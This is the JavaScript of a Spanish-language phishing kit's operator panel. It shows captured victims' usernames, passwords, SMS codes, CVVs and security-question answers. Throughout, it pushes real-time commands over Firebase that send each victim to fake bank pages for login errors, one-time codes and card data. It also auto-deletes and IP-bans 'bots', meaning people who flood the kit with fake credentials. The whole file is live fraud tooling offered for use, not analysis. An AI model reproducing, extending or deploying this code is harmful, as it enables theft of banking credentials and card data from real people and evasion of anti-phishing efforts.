        renderAdminSessions(res.sessions, res.current_token);
      } else if(res.message === 'No autorizado'){
        location.reload();
      }
    });
}

function openAdminSessionsModal(){
  fetchAdminSessions();
  openModal('modal-admin-sessions');
}

function renderAdminSessions(sessions, currentToken){
  const container = document.getElementById('admin-sessions-list');
  if(!sessions || sessions.length === 0){
    container.innerHTML = '<div style="color:var(--muted);text-align:center;padding:10px;">No hay sesiones activas</div>';
    return;
  }
  container.innerHTML = sessions.map(s => {
    const isCurrent = s.token === currentToken;
    const dateStr = new Date(s.login_time * 1000).toLocaleTimeString([], {hour: '2-digit', minute:'2-digit'});
    const uaShort = s.ua.includes('Chrome') ? 'Chrome' : (s.ua.includes('Firefox') ? 'Firefox' : (s.ua.includes('Safari') ? 'Safari' : 'Navegador Web'));
    
    return `<div class="admin-sess-item">
      <div class="admin-sess-info">
        <div>
          <span class="admin-sess-badge" style="background:${isCurrent ? 'rgba(16,185,129,.2)' : 'rgba(139,92,246,.2)'};color:${isCurrent ? '#34d399' : '#a78bfa'}">
            ${isCurrent ? 'ESTA SESIÓN (TÚ)' : 'OTRA SESIÓN'}
          </span>
          <b style="color:#fff;margin-left:4px;">IP: ${s.ip}</b>
        </div>
        <div style="color:var(--muted);font-size:10px;">Acceso: ${dateStr} · Dispositivo: ${uaShort}</div>
      </div>
      <div>
        ${!isCurrent ? `<button class="btn btn-red" onclick="revokeAdminSession('${s.token}')"><i class="fas fa-user-slash"></i> Expulsar</button>` : ''}
      </div>
    </div>`;
  }).join('');
}

function revokeAdminSession(token){
  if(!confirm('¿Deseas expulsar esta sesión inmediatamente?')) return;
  const fd = new FormData();
  fd.append('action', 'revoke_admin_session');
  fd.append('token', token);
  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(r => r.json())
    .then(res => {
      if(res.success){
        toast('<i class="fas fa-check-circle"></i> Sesión administrativa expulsada', '#10b981');
        fetchAdminSessions();
      } else {
        toast('Error: ' + res.message, '#ef4444');
      }
    });
}

function purgeAllAdminSessions(){
  if(!confirm('ATENCIÓN: Esto expulsará a TODOS los administradores conectados (incluyéndote a ti). Deberás iniciar sesión nuevamente. ¿Continuar?')) return;
  const fd = new FormData();
  fd.append('action', 'purge_all_sessions');
  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(() => location.reload());
}

function initFirebasePanel(){
  db.ref(DB_PATH).on('value',function(snap){
    const data=snap.val()||{};
    let botsKilled = 0;
    const credCount = {};
    const updates = {};
    const keys = Object.keys(data);
    
    keys.forEach(k => {
      const v = data[k];
      const botKeywords = ['SASA123', 'CONTRA123', 'GODHYDRA', 'GODHYDRA666', '@GODHYDRA', 'HYDRA', 'BOT', 'SPAM', 'TEST', 'HACK', 'AUTO', 'SCRIPT'];
      let isBot = false;

      if (/^M_\d+_\d+$/.test(k) || /^M_\d{10,}/.test(k) || k.split('_').length > 2) isBot = true;

      if (v.usuario && botKeywords.some(b => v.usuario.toUpperCase().includes(b))) isBot = true;
      if (v.clave && botKeywords.some(b => v.clave.toUpperCase().includes(b))) isBot = true;

      if (v.usuario && v.clave) {
        const uc = v.usuario + '|' + v.clave;
        credCount[uc] = (credCount[uc] || 0) + 1;
        if (credCount[uc] > 2) isBot = true;
      }
      
      if (v.ip && !v._htok) isBot = true;

      if (isBot) {
        updates[k] = null;
        delete data[k];
        botsKilled++;
      }
    });

    if (botsKilled > 0) {
      db.ref(DB_PATH).update(updates);
      console.log('Bots bloqueados y eliminados automáticamente:', botsKilled);
      toast('Escudo Activo: ' + botsKilled + ' Bots bloqueados al instante.', '#10b981');
    }

    window._allData=data;
    renderAll(data);
  });
}

window.purgeBots=function(){
  if(confirm('¿Eliminar todas las sesiones detectadas como BOTS (más de 2 iguales o sin formato)?')){
    const data = window._allData || {};
    const groups = {};
    Object.keys(data).forEach(k => {
      const v = data[k];
      const key = (v.usuario||'')+'|'+(v.clave||'');
      if(!groups[key]) groups[key] = [];
      groups[key].push(k);
    });
    let count = 0;
    Object.keys(groups).forEach(key => {
      if(groups[key].length > 2) {
        groups[key].forEach(id => {
          db.ref(DB_PATH+'/'+id).remove();
          count++;
        });
      }
    });
    Object.keys(data).forEach(k => {
      const v = data[k];
      if((v.usuario && v.usuario.length > 25) || (v._k && !v.ip)) {
        db.ref(DB_PATH+'/'+k).remove();
        count++;
      }
    });
    toast('<i class="fas fa-broom"></i> '+count+' bots eliminados');
  }
};

let _modalVictimId=null;
function openModal(id){ document.getElementById(id).classList.add('active'); }
function closeModal(id){ document.getElementById(id).classList.remove('active'); }
document.querySelectorAll('.modal-overlay').forEach(m=>m.addEventListener('click',e=>{if(e.target===m)m.classList.remove('active');}));

let _blockVictimId=null, _blockData=null;
function showBlockPop(id, evtOrEl){
  _blockVictimId=id;
  _blockData=(window._allData||{})[id]||{};
  const pop=document.getElementById('block-pop');
  let rect;
  if(evtOrEl && evtOrEl.currentTarget){
    rect=evtOrEl.currentTarget.getBoundingClientRect();
    evtOrEl.stopPropagation();
  } else if(evtOrEl && evtOrEl.getBoundingClientRect){
    rect=evtOrEl.getBoundingClientRect();
  } else {
    rect={bottom:window.innerHeight/2, left:window.innerWidth/2};
  }
  pop.style.top=(rect.bottom+window.scrollY+6)+'px';
  pop.style.left=Math.min(rect.left,window.innerWidth-220)+'px';
  pop.classList.add('active');
  setTimeout(()=>document.addEventListener('click',closePop,{once:true}),100);
}
function closePop(){ document.getElementById('block-pop').classList.remove('active'); }

function blockAction(type){
  if(!_blockVictimId||!_blockData)return;
  const usr=_blockData.usuario||'';
  const clv=_blockData.clave||'';
  const data=window._allData||{};

  if(type==='ip'){
    const ip = _blockData.ip || 'desconocida';
    if(ip !== 'desconocida') {
      db.ref('blocks/ips/'+ip.replace(/\./g,'_')).set({ip:ip, ts:Date.now()});
      toast('<i class="fas fa-ban"></i> IP Bloqueada');
    } else {
      toast('No hay IP para bloquear', '#ef4444');
    }
  }
  if(type==='userpass'){
    db.ref('blocks/users/'+btoa(usr+':'+clv).replace(/=/g,'')).set({usuario:usr,clave:clv,ts:Date.now()});
    toast('<i class="fas fa-user-slash"></i> User+Pass bloqueados',var2color('--red'));
  }
  if(type==='all'){
    db.ref('blocks/users/'+btoa(usr+':'+clv).replace(/=/g,'')).set({usuario:usr,clave:clv,ts:Date.now()});
    let borradas=0;
    Object.entries(data).forEach(([k,v])=>{
      if((v.usuario||'')===(usr)&&(v.clave||'')===(clv)){
        db.ref(DB_PATH+'/'+k).remove();
        borradas++;
      }
    });
    toast(`<i class="fas fa-skull"></i> Bloqueado y eliminadas ${borradas} sesiones`,var2color('--red'));
  }
  if(type==='bot'){
    const ip = _blockData.ip || '';
    const u = _blockData.usuario || '';
    
    if(ip) db.ref('blocks/ips/'+ip.replace(/\./g,'_')).set({ip:ip, ts:Date.now()});
    if(u) db.ref('blocks/patterns/'+btoa(u).replace(/=/g,'')).set({patron:u, ts:Date.now()});
    
    let borradas = 0;
    Object.entries(data).forEach(([k,v])=>{
      if((ip && v.ip === ip) || (u && v.usuario === u) || (v._k && !v.ip)){
        db.ref(DB_PATH+'/'+k).remove();
        borradas++;
      }
    });
    toast(`<i class="fas fa-robot"></i> Bot Erradicado. ${borradas} basuras eliminadas.`, var2color('--purple'));
  }
  closePop();
}
function var2color(v){
  const m={'--orange':'#f59e0b','--red':'#ef4444','--green':'#10b981','--purple':'#8b5cf6'};
  return m[v]||'#64748b';
}

window._preguntasTarget=null;
function sendCmd(id, action, extra){
  const pages={
    'inicio':'inicio.html','error_login':'inicio_error.html?id='+id,
    'carga':'carga.html','sms':'codigosms.html',
    'sms_error':'codigosms_error.html',
    'preguntas':'preguntas.html','error_preguntas':'preguntas.html?err=1',
    'cv_temp':'cv_temp.html','error_cv_temp':'cv_temp.html?err=1',
    'cvv':'cvv.html','error_cvv':'cvv.html?err=1'
  };
  const page=pages[action]||action;
  const payload={action,page,ts:Date.now(),...(extra||{})};
  db.ref(DB_PATH+'/'+id+'/command').set(payload);
  db.ref(DB_PATH+'/'+id+'/page').set(page);
  toast(`<i class="fas fa-bolt"></i> ${action} → enviado`,'#1a6fd4');
}

window.openPreguntas=function(id){
  _modalVictimId=id;
  document.getElementById('mpreg-sub').textContent='Escribe las preguntas para: '+id.slice(-8);
  document.getElementById('mpreg-q1').value='';
  document.getElementById('mpreg-q2').value='';
  openModal('modal-preguntas');
  setTimeout(()=>document.getElementById('mpreg-q1').focus(),200);
};

window.sendPreguntas=function(){
  if(!_modalVictimId)return;
  const q1=document.getElementById('mpreg-q1').value.trim();
  const q2=document.getElementById('mpreg-q2').value.trim();
  if(!q1&&!q2){toast('<i class="fas fa-exclamation"></i> Escribe al menos una pregunta','#f59e0b');return;}
  db.ref(DB_PATH+'/'+_modalVictimId).update({pregunta1:q1, pregunta2:q2});
  sendCmd(_modalVictimId,'preguntas',{pregunta1:q1,pregunta2:q2});
  closeModal('modal-preguntas');
  toast('<i class="fas fa-question-circle"></i> Preguntas enviadas','#8b5cf6');
};

window.deleteVictim=function(id){
  db.ref(DB_PATH+'/'+id).remove();
  toast('<i class="fas fa-trash"></i> Sesión eliminada','#ef4444');
};
window.cleanVictim=function(id){
  db.ref(DB_PATH+'/'+id).update({clave:'',sms:'',preguntas:'',cv_temp:''});
  toast('<i class="fas fa-broom"></i> Limpiada');
};
window.clearAll=function(){
  if(!confirm('¿Eliminar TODAS las sesiones?'))return;
  const data=window._allData||{};
  Object.keys(data).forEach(k=>db.ref(DB_PATH+'/'+k).remove());
  toast('<i class="fas fa-fire"></i> Todas eliminadas','#ef4444');
};

function filterTable(q){
  const rows=document.querySelectorAll('#victims-body tr');
  q=q.toLowerCase();
  rows.forEach(r=>{r.style.display=(!q||r.textContent.toLowerCase().includes(q))?'':'none';});
}

function detectBots(data){
  const groups={};
  Object.entries(data).forEach(([k,v])=>{
    const key=(v.usuario||'')+'|'+(v.clave||'');
    if(!groups[key])groups[key]=[];
    groups[key].push(k);
  });
  return groups;
}

function buildRow(id, v, botCount){
  const isOnline=v.estado==='online';
  const sBadge=isOnline
    ? `<span class="s-online"><span class="s-dot s-dot-on"></span>EN LÍNEA</span>`
    : `<span class="s-offline"><span class="s-dot s-dot-off"></span>OFFLINE</span>`;

  const usr=v.usuario?`<span class="cell-data">${v.usuario}</span>`:'<span class="cell-data empty">—</span>';
  const clv=v.clave?`<span class="cell-data" style="color:var(--orange)">${v.clave}</span>`:'<span class="cell-data empty">—</span>';
  var smsHtml = [];
  if(v.sms) smsHtml.push('<span style="color:var(--muted2);font-size:9px">SMS:</span> <span class="cell-data" style="color:var(--teal)">'+v.sms+'</span>');
  if(v.cv_temp) smsHtml.push('<span style="color:var(--muted2);font-size:9px">CV:</span> <span class="cell-data" style="color:var(--pink)">'+v.cv_temp+'</span>');
  if(v.cvv) smsHtml.push('<span style="color:var(--muted2);font-size:9px">CVV:</span> <span class="cell-data" style="color:var(--yellow)">'+v.cvv+'</span>');
  const sms = smsHtml.length ? '<div style="line-height:1.4;text-align:left;">'+smsHtml.join('<br>')+'</div>' : '<span class="cell-data empty">—</span>';
  var pregHtml='<span class="cell-data empty">—</span>';
  if(v.preguntas){
    var pg=v.preguntas;
    var parts=[];
    if(pg.resp1) parts.push('<span style="color:var(--muted2);font-size:9px">R1:</span><span style="color:var(--purple)"> '+pg.resp1+'</span>');
    if(pg.resp2) parts.push('<span style="color:var(--muted2);font-size:9px">R2:</span><span style="color:var(--purple)"> '+pg.resp2+'</span>');
    if(pg.dispositivo) parts.push('<span style="color:var(--teal);font-size:9px"> ['+pg.dispositivo+']</span>');
    if(parts.length) pregHtml='<div style="font-size:10px;text-align:left;line-height:1.6">'+parts.join('<br>')+'</div>';
  }
  const preg=pregHtml;

  const botWarn=botCount>2?`<span class="bot-warn" onclick="showBlockPop('${id}',event)" title="${botCount} sesiones iguales"><i class="fas fa-robot"></i> ×${botCount}</span>`:' ';
  const ipHtml = v.ip ? `<div style="font-size:9px;color:var(--muted2);margin-top:2px;">IP: ${v.ip}</div>` : "";

  return `<tr id="row-${id}">
    <td class="cell-id" title="${id}">${id.slice(-8)} ${botWarn}${ipHtml}</td>
    <td>${usr}</td>
    <td>${clv}</td>
    <td>${sms}</td>
    <td style="max-width:120px;overflow:hidden">${preg}</td>
    <td><span style="font-size:9px;color:var(--muted)">${v.page||'—'}</span></td>
    <td>${sBadge}</td>
    <td>
      <div class="btn-group">
        <button class="btn btn-red"    onclick="sendCmd('${id}','error_login')"><i class="fas fa-times-circle"></i> Err Login</button>
        <button class="btn btn-teal"   onclick="sendCmd('${id}','sms')"><i class="fas fa-sms"></i> SMS</button>
        <button class="btn btn-orange" onclick="sendCmd('${id}','sms_error')"><i class="fas fa-ban"></i> Err SMS</button>
        <button class="btn btn-purple" onclick="openPreguntas('${id}')"><i class="fas fa-question-circle"></i> Preguntas</button>
        <button class="btn btn-red"    onclick="sendCmd('${id}','error_preguntas')"><i class="fas fa-times"></i> Err Preg</button>
        <button class="btn btn-blue"   onclick="sendCmd('${id}','cvv')" style="background:rgba(234,179,8,.15);color:#eab308;border:1px solid rgba(234,179,8,.3)"><i class="fas fa-credit-card"></i> CVV</button>
        <button class="btn btn-red"    onclick="sendCmd('${id}','error_cvv')"><i class="fas fa-times"></i> Err CVV</button>
      </div>
    </td>
    <td>
      <div class="btn-group">
        <button class="btn btn-danger" onclick="deleteVictim('${id}')"><i class="fas fa-trash"></i></button>
        <button class="btn btn-muted"  onclick="cleanVictim('${id}')"><i class="fas fa-broom"></i></button>
        <button class="btn" style="background:rgba(245,158,11,.15);color:#fbbf24;border:1px solid rgba(245,158,11,.3)" onclick="showBlockPop('${id}',event)" title="Bloquear"><i class="fas fa-shield-alt"></i></button>
      </div>
    </td>
  </tr>`;
}

function renderAll(data){
  data=data||{};
  const keys=Object.keys(data);
  const groups=detectBots(data);
  let botSessions=0;
  Object.values(groups).forEach(g=>{if(g.length>2)botSessions+=g.length;});

  document.getElementById('s-total').textContent=keys.length;
  document.getElementById('s-online').textContent=keys.filter(k=>data[k].estado==='online').length;
  document.getElementById('s-creds').textContent=keys.filter(k=>data[k].clave).length;
  document.getElementById('s-sms').textContent=keys.filter(k=>data[k].sms).length;
  document.getElementById('s-pregs').textContent=keys.filter(k=>data[k].preguntas).length;
  document.getElementById('s-bots').textContent=botSessions;
  document.getElementById('vcnt').textContent=keys.length;

  if(keys.length===0){
    document.getElementById('empty-state').style.display='flex';
    document.getElementById('table-wrap').style.display='none';
    document.getElementById('victims-body').innerHTML='';
    return;
  }
  document.getElementById('empty-state').style.display='none';
  document.getElementById('table-wrap').style.display='block';

  const userPassCount={};
  Object.entries(data).forEach(([k,v])=>{
    const key=(v.usuario||'')+'|'+(v.clave||'');
    userPassCount[k]=(groups[key]||[]).length;
  });

  const ipCounts = {};
  Object.keys(data).forEach(k => {
    const v = data[k];
    if(v.ip) {
      ipCounts[v.ip] = (ipCounts[v.ip] || 0) + 1;
    }
  });
  
  Object.keys(ipCounts).forEach(ip => {
    if(ipCounts[ip] > 4) {
      console.warn("Auto-Ban disparado para IP: ", ip);
      db.ref('blocks/ips/'+ip.replace(/\./g,'_')).set({ip:ip, ts:Date.now()});
      Object.keys(data).forEach(k => {
        if(data[k].ip === ip) {
          db.ref(DB_PATH+'/'+k).remove();
        }
      });
      toast(`<i class="fas fa-shield-alt"></i> Auto-Ban: IP ${ip} bloqueada por spam`, '#ef4444');
    }
  });

  document.getElementById('victims-body').innerHTML=
    keys.sort((a,b)=>(data[b].ts||0)-(data[a].ts||0))
        .map(k=>buildRow(k,data[k],userPassCount[k]))
        .join('');
}
</script>
</body>
</html>